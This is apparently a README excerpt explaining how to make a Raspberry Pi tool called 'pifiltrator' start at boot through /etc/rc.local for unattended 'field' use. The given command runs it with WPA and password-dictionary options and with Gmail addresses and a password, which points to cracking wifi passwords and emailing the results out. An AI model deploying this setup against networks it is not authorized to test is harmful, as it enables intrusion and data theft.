The ideal hardware for this program is the Raspberry Pi. 

Since in the field you won't have a display or keyboard, it is important to set it up properly to run once the device turns on.

####Step 1: Locate rc.local
This file is very important for us; it runs any code within it on boot, and is located here:

`/etc/rc.local`

####Step 2: Insert code
Now you want to run the program with the proper arguments, in the background (so it doesn't hold up rc.local), and with a slight delay to allow the device to finish booting.

Add this line above the `exit 0` in rc.local:

`(cd <pifiltrator.py location>;sleep 20;python pifiltrator.py -bg -addr myaddress@gmail.com -usr pifiltrator@gmail.com -pass pifiltrator -wpa -dict <dictionary location>)&`